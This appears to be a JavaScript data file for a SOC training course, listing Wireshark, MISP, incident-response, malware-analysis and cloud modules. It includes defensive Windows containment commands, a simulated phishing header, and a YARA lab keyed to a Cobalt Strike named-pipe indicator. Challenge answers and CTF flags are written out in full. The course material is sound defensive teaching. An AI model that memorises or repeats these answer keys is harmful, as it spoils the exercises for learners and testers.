          { id: 64, title: "Right-Click → Follow TCP / HTTP Stream", image: "/soc-slides/module-05/wireshark/64.png" },
          { id: 65, title: "Searching for EXE Payloads (Magic Bytes 4D:5A)", image: "/soc-slides/module-05/wireshark/65.png" },
          { id: 66, title: "Filtering PE Magic Bytes (http.file_data == 4d:5a)", image: "/soc-slides/module-05/wireshark/66.png" },
          { id: 67, title: "Applying Context Menu Filters (Apply as Filter)", image: "/soc-slides/module-05/wireshark/67.png" },
          { id: 68, title: "Exporting Objects Overview", image: "/soc-slides/module-05/wireshark/68.png" },
          { id: 69, title: "File → Export Objects → HTTP", image: "/soc-slides/module-05/wireshark/69.png" },
          { id: 70, title: "Exporting HTTP Object List (c119-OpenWire.pcap)", image: "/soc-slides/module-05/wireshark/70.png" },
          { id: 71, title: "Decrypting HTTPS Traffic", image: "/soc-slides/module-05/wireshark/71.png" },
          { id: 72, title: "Filtering TLS Client Hello (tls.handshake.type eq 1)", image: "/soc-slides/module-05/wireshark/72.png" },
          { id: 73, title: "Encrypted TLS Stream Prior to Key Log", image: "/soc-slides/module-05/wireshark/73.png" },
          { id: 74, title: "Opening Preferences for TLS Keys", image: "/soc-slides/module-05/wireshark/74.png" },
          { id: 75, title: "Navigating to Protocols → TLS", image: "/soc-slides/module-05/wireshark/75.png" },
          { id: 76, title: "Loading Pre-Master-Secret Key Log File", image: "/soc-slides/module-05/wireshark/76.png" },
          { id: 77, title: "Encrypted Client Hello + Decrypted HTTP Overlay", image: "/soc-slides/module-05/wireshark/77.png" },
          { id: 78, title: "Follow Decrypted HTTP Stream Payload", image: "/soc-slides/module-05/wireshark/78.png" },
          { id: 79, title: "Network Forensics Lab", image: "/soc-slides/module-05/wireshark/79.png" },
          { id: 80, title: "Alert Investigation vs Proactive Threat Hunting", image: "/soc-slides/module-05/wireshark/80.png" },
          { id: 81, title: "OpenWire PCAP Lab — C2 IP & Port (Q1–Q2)", image: "/soc-slides/module-05/wireshark/81.png" },
          { id: 82, title: "Wireshark Statistics → Conversations", image: "/soc-slides/module-05/wireshark/82.png" },
          { id: 83, title: "Identifying High-Volume IPv4 Conversations", image: "/soc-slides/module-05/wireshark/83.png" },
          { id: 84, title: "Filtering Initial SYN Packet (tcp.flags == 0x02)", image: "/soc-slides/module-05/wireshark/84.png" },
          { id: 85, title: "Verifying SYN/ACK Handshake on Port 61616", image: "/soc-slides/module-05/wireshark/85.png" },
          { id: 86, title: "OpenWire PCAP Lab — Vulnerable Service (Q3)", image: "/soc-slides/module-05/wireshark/86.png" },
          { id: 87, title: "Follow TCP Stream — ActiveMQ OpenWire RCE Payload", image: "/soc-slides/module-05/wireshark/87.png" },
          { id: 88, title: "OpenWire PCAP Lab — C2, Dropped Binary & Class (Q4–Q6)", image: "/soc-slides/module-05/wireshark/88.png" },
          { id: 89, title: "Filtering Payload Request (http.request.uri matches \".xml\")", image: "/soc-slides/module-05/wireshark/89.png" },
          { id: 90, title: "Inspecting invoice.xml ProcessBuilder Command", image: "/soc-slides/module-05/wireshark/90.png" },
          { id: 91, title: "OpenWire PCAP Lab — CVE Identifier (Q7)", image: "/soc-slides/module-05/wireshark/91.png" },
          { id: 92, title: "OpenWire PCAP Lab — Patched Class & Method (Q8)", image: "/soc-slides/module-05/wireshark/92.png" },
          { id: 93, title: "Patch Diff Verification (AMQ-9370 validateIsThrowable)", image: "/soc-slides/module-05/wireshark/93.png" }
        ]
      },
      {
        id: "misp",
        title: "MISP",
        slides: [
          { id: 21, title: "Cyber Threat Intelligence", image: "/soc-slides/module-05/misp/21.png" },
          {
            id: 22,
            title: "MISP — Download MISP",
            image: "/soc-slides/module-05/misp/22.png",
            link: {
              label: "Download MISP Images",
              url: "https://images.misp-project.org/latest_MISP/",
              buttonText: "Download MISP"
            }
          },
          { id: 23, title: "MISP Use Cases & Threat Intelligence", image: "/soc-slides/module-05/misp/23.png" },
          { id: 24, title: "What Does MISP Support?", image: "/soc-slides/module-05/misp/24.png" },
          { id: 25, title: "How to Add an Event (Case Workflow)", image: "/soc-slides/module-05/misp/25.png" },
          { id: 26, title: "MISP Event Workflow Steps", image: "/soc-slides/module-05/misp/26.png" },
          { id: 27, title: "Add Event — Fake Zoom BlackSuit Case", image: "/soc-slides/module-05/misp/27.png" },
          { id: 28, title: "Add Attribute — External Analysis Link", image: "/soc-slides/module-05/misp/28.png" },
          { id: 29, title: "Event Attributes View", image: "/soc-slides/module-05/misp/29.png" },
          { id: 30, title: "Enrich Event Preparation (71 Attributes)", image: "/soc-slides/module-05/misp/30.png" },
          { id: 31, title: "Enrich Event — DNS, YARA Query & MalwareBazaar", image: "/soc-slides/module-05/misp/31.png" },
          { id: 32, title: "Generated Hash YARA Rules from Enrichment", image: "/soc-slides/module-05/misp/32.png" },
          { id: 33, title: "Publish Event Confirmation", image: "/soc-slides/module-05/misp/33.png" },
          { id: 34, title: "Get Feeds Overview", image: "/soc-slides/module-05/misp/34.png" },
          { id: 35, title: "Sync Actions → List Feeds", image: "/soc-slides/module-05/misp/35.png" },
          { id: 36, title: "Enable & Fetch CIRCL OSINT Feeds", image: "/soc-slides/module-05/misp/36.png" },
          { id: 37, title: "Administration → Jobs", image: "/soc-slides/module-05/misp/37.png" },
          { id: 38, title: "Monitoring MISP Background Fetch & Enrichment Jobs", image: "/soc-slides/module-05/misp/38.png" },
          {
            id: 39,
            title: "MISP Book Reference",
            image: "/soc-slides/module-05/misp/39.png",
            link: {
              label: "Official MISP Book & Documentation",
              url: "https://github.com/MISP/misp-book/",
              buttonText: "Open MISP Book"
            }
          }
        ]
      }
    ],

    slides: [],

    theory: {
      overview: "Proactive threat detection transforms defensive operations from reactive firefighting into systematic adversary hunting.",
      sections: [
        {
          heading: "1. MITRE ATT&CK Core Tactic Summary for Hunters",
          content: "Enterprise hunters prioritize hypothesis development along these technique categories:",
          table: {
            headers: ["Tactic ID", "Name", "Key Techniques to Hunt"],
            rows: [
              ["TA0001", "Initial Access", "T1566 Phishing, T1190 Exploit Public-Facing App"],
              ["TA0002", "Execution", "T1059.001 PowerShell, T1059.003 Windows Command Shell"],
              ["TA0003", "Persistence", "T1547 Boot or Logon Autostart, T1053 Scheduled Task/Job"],
              ["TA0006", "Credential Access", "T1003 OS Credential Dumping (LSASS, SAM, NTDS.dit)"],
              ["TA0008", "Lateral Movement", "T1021.002 SMB/Windows Admin Shares (PsExec), T1021.006 WMI"]
            ]
          }
        }
      ]
    },

    lab: {
      title: "Interactive YARA Rule Matcher",
      scenario: "Review the simulated memory string dump of a suspected Trojan. Identify the malicious named pipe string to complete the YARA detection rule.",
      type: "yara-validator-sim",
      memoryDumpStrings: [
        "KERNEL32.DLL",
        "VirtualAlloc",
        "WriteProcessMemory",
        "\\\\.\\pipe\\msagent_55a9b",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
      ],
      taskInstructions: "1. Inspect the memory dump.\n2. Spot the telltale Cobalt Strike default named pipe: '\\\\.\\pipe\\msagent_55a9b'.\n3. This pipe name validates the signature."
    },

    challenge: {
      question: "What is the exact named pipe string identified in the malware memory dump?",
      targetKey: "\\\\.\\pipe\\msagent_55a9b",
      flag: "flag{yara_m1tr3_att4ck_hunt3r}",
      hint: "The named pipe is '\\\\.\\pipe\\msagent_55a9b'. The flag is flag{yara_m1tr3_att4ck_hunt3r}",
      points: 150
    }
  },

  {
    id: "soc-mod-06",
    slug: "incident-response",
    moduleNumber: "06",
    title: "Incident Response",
    category: "ir",
    categoryLabel: "Incident Response",
    status: "locked",
    progress: 0,
    difficulty: "Advanced",
    duration: "65 Mins",
    slideCount: 16,
    labCount: "4 Simulation Labs",
    tags: ["NIST SP 800-61", "Host Containment", "Playbooks"],
    skills: ["Incident Lifecycle", "Host Containment", "Network Isolation", "Remediation Playbooks", "Evidence Preservation"],
    summary: "Execute the NIST SP 800-61 IR lifecycle. Triage malicious phishing emails, execute emergency host containment, and neutralize live ransomware outbreaks.",

    slides: [
      {
        id: 1,
        title: "The NIST Incident Response Lifecycle",
        subtitle: "NIST SP 800-61 Rev 2 Four-Phase Standard",
        bullets: [
          "Phase 1: Preparation (Hardening, playbooks, tools, training, jump kits).",
          "Phase 2: Detection & Analysis (Continuous triage, scoping incident boundaries, determining severity).",
          "Phase 3: Containment, Eradication & Recovery (Host isolation, account resets, malware removal, system restoration).",
          "Phase 4: Post-Incident Activity (Lessons Learned, forensic post-mortem, metrics review)."
        ],
        diagram: `
 ┌────────────────────────────────────────────────────────┐
 │                    1. PREPARATION                      │
 └──────────────────────────┬─────────────────────────────┘
                            ▼
 ┌────────────────────────────────────────────────────────┐
 │               2. DETECTION & ANALYSIS                  │
 └──────────────────────────┬─────────────────────────────┘
                            ▼
 ┌────────────────────────────────────────────────────────┐
 │       3. CONTAINMENT, ERADICATION & RECOVERY           │
 └──────────────────────────┬─────────────────────────────┘
                            ▼
 ┌────────────────────────────────────────────────────────┐
 │                4. POST-INCIDENT ACTIVITY               │
 └────────────────────────────────────────────────────────┘`
      },
      {
        id: 2,
        title: "Ransomware Emergency Containment Playbook",
        subtitle: "Actions in the First 10 Minutes of Outbreak",
        bullets: [
          "Minute 0-2: Sever the Network — Isolate infected host via EDR network containment or physical cable disconnect. DO NOT power off (preserves RAM!).",
          "Minute 2-5: Scope Lateral Infection — Check Active Directory for mass kerberoasting or anomalous SMB writes across network file shares.",
          "Minute 5-7: Kill Active Process & Revoke Credentials — Suspend malicious PID, reset compromised Domain Admin tokens.",
          "Minute 7-10: Block C2 & External Communications — Apply immediate firewall blackholes and DNS RPZ blocks."
        ],
        diagram: `
 [ RANSOMWARE DETECTED ] ➔ [ ISOLATE HOST (EDR) ] ➔ [ DO NOT SHUT DOWN (Preserve RAM) ]
                                    │
 [ Reset Compromised AD Account ] <─┴─> [ Blackhole C2 IP on Perimeter Firewall ]`
      },
      {
        id: 3,
        title: "Phishing Email Header Forensics",
        subtitle: "Unmasking Spoofed Senders in MIME Headers",
        bullets: [
          "Look at the `Received:` headers from bottom to top (bottom-most is the originating sending server).",
          "`Authentication-Results`: Check SPF (Sender Policy Framework), DKIM (DomainKeys Identified Mail), and DMARC passes or fails.",
          "`Reply-To`: Often differs from the display name to redirect victim responses to the attacker inbox.",
          "Attachment Triage: Check hash on VirusTotal, inspect macros in `.docm` or `.xlsm` using `olevba`."
        ]
      }
    ],

    theory: {
      overview: "When active intrusion occurs, seconds matter. Here are the operational commands and playbooks utilized by Incident Responders.",
      sections: [
        {
          heading: "1. Critical Containment Commands",
          content: "Use these operational commands to sever attacker control on Windows hosts:",
          codeBlock: `# 1. Emergency Host Isolation (Windows Firewall block all except management)
netsh advfirewall set allprofiles state on
netsh advfirewall firewall add rule name="EMERGENCY_ISOLATE" dir=out action=block
netsh advfirewall firewall add rule name="EMERGENCY_ISOLATE_IN" dir=in action=block

# 2. Kill Malicious Process Tree
taskkill /F /PID [MALICIOUS_PID] /T

# 3. Disable Compromised Active Directory Account
Disable-ADAccount -Identity "CompromisedUser"

# 4. Dump RAM for Forensics using WinPmem
winpmem.exe -o C:\\Forensics\\mem_dump.raw`
        }
      ]
    },

    lab: {
      title: "Interactive Phishing Email Header Analyzer",
      scenario: "A finance employee reported an email claiming to be from the CEO demanding urgent wire transfer. Review the raw email headers to identify the real sender IP and phishing attachment.",
      type: "email-header-sim",
      rawHeaders: `From: "CEO John Miller" <john.miller@ceo-corporate.com>
To: sarah.connor@corp.local
Subject: URGENT: Wire Transfer Invoice Attached
Date: Thu, 26 Nov 2026 04:12:10 +0000
Return-Path: <attacker@spoofed-phish-domain.xyz>
Received: from mail.spoofed-phish-domain.xyz (mail.spoofed-phish-domain.xyz [198.51.100.77])
    by mail.corp.local with ESMTP id a91k28fa;
Authentication-Results: mail.corp.local;
    spf=fail (sender IP 198.51.100.77 is not permitted)
    dmarc=fail (p=reject)
Attachment: Invoice_November_2026.pdf.exe
SHA256: e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855`,
      taskInstructions: "1. Inspect the Authentication-Results: SPF and DMARC failed.\n2. Note the originating IP address: 198.51.100.77.\n3. Identify the double extension in the attachment: 'Invoice_November_2026.pdf.exe'."
    },

    challenge: {
      question: "What is the true originating IP address of the attacker mail server that sent the spoofed email?",
      targetKey: "198.51.100.77",
      flag: "flag{ph1sh1ng_c0nta1nm3nt_succ3ss}",
      hint: "Look at the Received header and Authentication-Results: sender IP is 198.51.100.77. The flag is flag{ph1sh1ng_c0nta1nm3nt_succ3ss}",
      points: 150
    }
  },

  {
    id: "soc-mod-07",
    slug: "forensic-investigation-malware-analysis",
    moduleNumber: "07",
    title: "Forensic Investigation and Malware Analysis",
    category: "ir",
    categoryLabel: "Forensics & Malware",
    status: "locked",
    progress: 0,
    difficulty: "Advanced",
    duration: "70 Mins",
    slideCount: 18,
    labCount: "Slides Only",
    tags: ["Static Analysis", "Dynamic Analysis", "ProcMon & INetSim"],
    skills: ["Memory Forensics", "Static Analysis", "Dynamic Sandboxing", "ProcMon Triage", "PowerShell Deobfuscation"],
    summary: "Perform static and dynamic malware analysis: hashes, strings, VirusTotal, Process Monitor (ProcMon), PowerShell decompression, and INetSim execution capture.",

    slides: [
      { id: 1, title: "Malware Analysis", image: "/soc-slides/module-07/1.png" },
      { id: 2, title: "Static Analysis", image: "/soc-slides/module-07/2.png" },
      { id: 3, title: "HASH (SHA256 Verification)", image: "/soc-slides/module-07/3.png" },
      { id: 4, title: "Strings (strings, FLOSS, PEStudio)", image: "/soc-slides/module-07/4.png" },
      { id: 5, title: "Upload (VirusTotal & Any.Run)", image: "/soc-slides/module-07/5.png" },
      { id: 6, title: "Dynamic Analysis", image: "/soc-slides/module-07/6.png" },
      { id: 7, title: "Open The File", image: "/soc-slides/module-07/7.png" },
      { id: 8, title: "ProcMon Filter (Process Name & Parent ID)", image: "/soc-slides/module-07/8.png" },
      { id: 9, title: "ProcMon Process Monitor Inspection", image: "/soc-slides/module-07/9.png" },
      { id: 10, title: "Decode PowerShell Command", image: "/soc-slides/module-07/10.png" },
      { id: 11, title: "Compressed Base64 Output", image: "/soc-slides/module-07/11.png" },
      { id: 12, title: "Compressed Gzip Data Inspection", image: "/soc-slides/module-07/12.png" },
      { id: 13, title: "Decompressed Payload", image: "/soc-slides/module-07/13.png" },
      { id: 14, title: "Content (Deobfuscated Powerfun Script)", image: "/soc-slides/module-07/14.png" },
      { id: 15, title: "Decode Domain & INetSim Setup", image: "/soc-slides/module-07/15.png" },
      { id: 16, title: "INetSim Simulated Network Services", image: "/soc-slides/module-07/16.png" },
      { id: 17, title: "Act As A Hacker (Hosts Redirect)", image: "/soc-slides/module-07/17.png" },
      { id: 18, title: "Act As A Hacker (Reverse Shell Listener)", image: "/soc-slides/module-07/18.png" }
    ],

    lab: null,
    challenge: null
  },

  {
    id: "soc-mod-08",
    slug: "soc-for-cloud-environments",
    moduleNumber: "08",
    title: "SOC for Cloud Environments",
    category: "ir",
    categoryLabel: "Cloud Defense",
    status: "locked",
    progress: 0,
    difficulty: "Advanced",
    duration: "60 Mins",
    slideCount: 1,
    labCount: "Cloud Challenges",
    tags: ["AWS", "Microsoft Azure", "Google Cloud"],
    skills: ["AWS CloudTrail", "Microsoft Azure", "Google Cloud", "Cloud IAM Auditing", "Cloud Challenges"],
    summary: "Interactive cloud defense workspace covering AWS, Microsoft Azure, and Google Cloud environments with direct CyberWarfare cloud challenges.",

    flipCard: {
      badge: "MODULE 08 • CLOUD DEFENSE",
      title: "SOC for Cloud Environments",
      subtitle: "Multi-Cloud Security Operations & Challenges",
      description: "Press below to launch hands-on cloud security challenges across AWS, Microsoft Azure, and Google Cloud.",
      image: "/soc-slides/module-08/cloud-flip-card.jpg",
      buttonLabel: "Go To Labs",
      labUrl: "https://infinity.cyberwarfare.live/cloud/challenges",
      providers: ["AWS", "Microsoft Azure", "Google Cloud"]
    },

    slides: [],
    lab: null,
    challenge: null
  }
];
